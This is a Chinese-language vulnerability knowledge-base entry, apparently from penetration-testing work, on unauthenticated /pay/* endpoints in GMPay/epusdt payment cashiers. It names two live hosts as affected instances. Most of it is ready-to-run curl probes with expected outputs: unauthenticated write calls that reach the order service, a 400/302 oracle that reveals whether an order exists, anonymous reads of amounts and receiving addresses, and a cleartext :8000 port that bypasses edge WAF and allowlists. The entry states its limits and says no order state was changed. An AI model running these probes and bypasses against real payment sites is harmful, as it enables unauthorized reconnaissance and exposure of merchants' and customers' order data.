# GMPay / epusdt 收银台 /pay/* 零鉴权（含 /pay/return 两级订单存在性 oracle）

> 同一产品同一路径族的多个实例：coin.clygen.com（task#211 / task#218）、pay.yinlujing.com（task#218 / task#216）。
> 本条在写面基础上补齐 `/pay/return/{trade_id}` 的**两级字节可分 oracle**、**10008 vs 10009 写面判据**、**双对照法** 与 **Caddy/nginx 整前缀反代判据**。

## 前置
- 目标为 GMPay v2.0.0（GMWalletApp/epusdt，Go + Echo）收银台域，Caddy/nginx 前置。
- 零 Cookie / 零 Authorization / 零自定义鉴权头；`curl -sk --noproxy '*'` 直连（走代理会 000/TLS EOF/改写响应 = 假阴性）；串行 ≥2–3s。
- 「存在」档需要 trade_id：来自 `/cashier/{trade_id}`、`/pay/checkout-counter/{trade_id}` 的 301 Location，或客服/截图/日志。
- trade_id 生成：`order_service.go` GenerateCode() = 18 字节 crypto/rand → base64 RawURL 24 字符（144bit），不可离线构造/枚举。

## 一、写面（零鉴权直达业务层）
| 接口 | 请求 | 回显 | 读法 |
|---|---|---|---|
| 写 | `POST /pay/submit-tx-hash/{id}` body `{}` | 400/129B `{"status_code":10009,"message":"failed to parse request params"}` | 已过身份守卫，落参数绑定层 |
| 写 | `POST /pay/switch-network` body `{}` | 400/129B 同 10009 | 同上 |
| 写 | `POST /pay/submit-tx-hash/{id}` body `{"block_transaction_id":"0x00…00"}`（64 hex 占位） | 400/119B `{"status_code":10008,"message":"order does not exist"}` | **ctx.Bind + ValidateStruct 全过，handler 执行到 service 查库** |
| 写 | `POST /pay/switch-network` body `{"trade_id":"<24字符>","token":"USDT","network":"tron"}` | 400/119B 同 10008 | 三段字段校验全过，进 service |

源码判据（离线）：`src/route/router.go:61-74` `payRoute := e.Group("/pay")` 整组零 middleware；对照 L83 `gmpayV1.POST("/order/create-transaction", comm.Ctrl.CreateTransaction, middleware.CheckApiSign())`、L269 `authed := adminV1.Group("", middleware.CheckAdminJWT())`。
`src/controller/comm/pay_controller.go:95` SubmitTxHash、`order_controller.go:80` SwitchNetwork 均 `ctx.Bind → ValidateStruct → service.Xxx`，全链无鉴权；swagger 自述 SubmitTxHash 走「the same manual payment processing path used by admin mark-paid」⇒ 持 trade_id 者可用它替代后台 mark-paid 推进付款态。

## 二、读面 /pay/return/{trade_id}：两级订单存在性 oracle

```bash
H='https://<cashier-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sk -m 20 -H "User-Agent: $UA")

# 档1：不存在的 trade_id
curl "${C[@]}" -D - -o /dev/null "$H/pay/return/zz-noreturn-103547"
# HTTP/2 400 / 119B / content-type: application/json
# {"status_code":10008,"message":"order does not exist","data":null,"request_id":"..."}
# 头含 via: 1.1 Caddy、x-request-id

# 档2：真实存在的 trade_id（自有单，已过期 status=3）
curl "${C[@]}" -D - -o /dev/null "$H/pay/return/<REAL_TRADE_ID>"
# HTTP/2 302 / 0B / location: /pay/checkout-counter/<REAL_TRADE_ID>
# body 空，sha256 e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
```

**两档三处同时分层**：状态码 400 vs 302、体积 119B vs 0B、body JSON vs 空；`Location` 还会明文回显 trade_id。

源码对应 `src/model/service/epay_return.go:ResolveEPayReturnRedirect`：`GetOrderInfoByTradeId` 成功但 `!isEPayOrder(order) || order.Status != StatusPaySuccess` → 返回 `buildCheckoutCounterPath(order.TradeId)`（302）；查询失败 → `constant 10008`。`payment_type=gmpay` 非 epay，故落「回跳收银台」分支。

形态无关性：19 位数字单号 `2099123123595999999` 与 24 字符 token 都落 10008 档 ⇒ oracle 不依赖 trade_id 形态。

## 三、其余读面（同批定性）
| 接口 | 回显 | 读法 |
|---|---|---|
| `GET /pay/check-status/{id}` | 400/119B 10008 | 已查订单表（业务层可达） |
| `GET /pay/checkout-counter-resp/{id}` | 400/119B 10008；命中档 200/458B 含 amount/actual_amount/token/network/receive_address/status/expiration_time/server_time | 订单对象全字段读 |
| `GET /pay/checkout-counter/{id}` | 301 Location: `/cashier/{id}` | trade_id 明文外泄通道；**Location 原样回显用户可控路径参数** |

## 四、三重对照法（先做这一步，避免把边缘掩码当结论）
| 探针 | 期望 | 结论 |
|---|---|---|
| `GET /pay/zzqprobe_none` | 404 / 106B Echo 原生 JSON `{"status_code":404,"message":"Not Found",...}` | `/pay` 下无 SPA catch-all，路由存在性可被干净区分 |
| `GET /admin/api/v1/config` | 401 / 125B `{"status_code":401,"message":"missing authorization header",...}` | 鉴权门在该实例真实生效，排除「全站裸奔 / 统一放行」的伪结论 |
| `GET /pay/check-status/zzqprobe_n0tx1` | 400 / 119B 10008 | 零鉴权直达业务层 |

## 五、边缘判据：Caddy 整前缀反代
```bash
curl "${C[@]}" -o /dev/null -w '%{http_code} %{size_download}B\n' -X POST "$H/" -H 'Content-Length: 0'
# 期望 HTTP/2 404 / 0B，头仅 server: Caddy + x-robots-tag，无 via / 无 x-request-id / 无 content-type
```
⇒ 根路径未被反代，`epusdt` 的 `e.POST("/")` → "hello epusdt" 在本 vhost 不可达；而 `/pay/*` 下未注册路径仍会穿到后端（带 via/x-request-id），说明 Caddy 按 `/pay/` **整前缀**反代，不是逐路径白名单。上游指纹只能靠 `/payments/gmpay/v1/config` 的 version=v2.0.0 与 `/pay/*` 的 10xxx 错误码族判定。

## 六、明文镜像端口旁路（常见 :8000）
nginx/Caddy 只挡域名 443；部分部署把同一 Go 进程直接监听高位明文端口，`Host` 头填域名即可：
```bash
curl -sS --noproxy '*' -D - -H 'Host: <domain>' "http://<ip>:8000/pay/check-status/zzqprobe_n0tx1"
# HTTP/1.1 400 Bad Request / 119B / {"status_code":10008,...}
# 响应无 Server 头（nginx 不参与）、有 X-Request-Id；/pay/zzqprobe_none=404/106B、/admin/api/v1/config=401/125B 与 443 逐项同构
```
⇒ 旁路入口成立：只作用于 nginx/Caddy 层的边缘策略（WAF、路径白名单、限速、IP 白名单）在明文端口上全部失效。相关内容另见 kb `gmpay-cleartext-mirror-port-hash-bypass`（同 IP:8000 镜像 443 首页且 md5 逐字节相同）。

## 七、判据速查
| 观测 | 结论 |
|---|---|
| `10009 failed to parse request params` | 已进 handler 的参数绑定层（鉴权缺失成立，但不能单独证明业务可达） |
| `10008 order does not exist` | 已通过 Bind + ValidateStruct 并查订单表 → 业务层可达（决定性；写面带完整 body 时必须看到这条） |
| `10013 order is not awaiting payment` | 订单存在但状态不对（自有单上验证零副作用） |
| 存在 trade_id → 302 + Location 回显 | 订单存在性 oracle 的阳性档；可据此筛选有效单 |
| `404 / 106B` Echo JSON | 路由不存在（阴性对照） |
| `404 / 0B` 仅 `server: Caddy` | Caddy 自身 404，根路径未反代 |
| 任何 401/403 | 该实例已修，结论不成立 |

## 八、影响与边界
- 已证：`/pay/*` 六个端点零鉴权；写面直达业务层（10008 而非 10009）；`/pay/return` 两级 oracle 可用；Caddy 整前缀放行使 `/pay` 组其余路径也可被探测；明文端口可完整镜像 443 行为。
- 已证：命中档 `/pay/checkout-counter-resp/{id}` 回吐金额、币种/网络、收款地址、过期时间（订单对象匿名读）。
- **未证 / 不可夸大**：未建单、未支付、未提交真实 tx_hash、未调用 mark-paid、未改动任何订单状态。`submit-tx-hash` 的状态推进被 `ValidateManualOrderPayment` 的链上校验（tx 须落在 `order.ReceiveAddress` 且金额匹配）阻断；`switch-network` 要求父单存在且 `status ∈ {WaitPay, WaitSelect}`。10044/10045/10046 三档（要求 EPay + 已支付）零样本。
- trade_id 为 144bit crypto/rand，不可枚举 ⇒ 本条定性为「零鉴权可达 + 任意人可驱动的状态机入口」，定级 medium（考虑明文端口旁路），不是「可匿名伪造到账」。
- 相关负面情报：公开建单入口 `/payments/gmpay/v1/order/create-transaction` 与 `/payments/epay/v1/order/create-transaction/submit.php` 需 `api_keys` secret，统一 401 `signature verification failed`，不可用于枚举 pid（见 kb `gmpay-v2.0.0-gmwalletapp-epusdt-公开收银台面已封账-双建单入口须持有-api_keys`）。

## 九、失败常见原因
- 走平台/本机代理 → 000 / TLS EOF / 响应被改写。
- 打错 vhost（收银台域与后台域不同）→ 403/404。
- 目标已加鉴权 → 401/403（此时 10008/10009 不会出现）。
- 用空体 10009 直接下结论 → 只证明绑定层，须补 10008 或 10013。
- 用真实 trade_id 做写面探测 → 可能扰动真实订单，务必用不存在的随机 24 字符 base64url。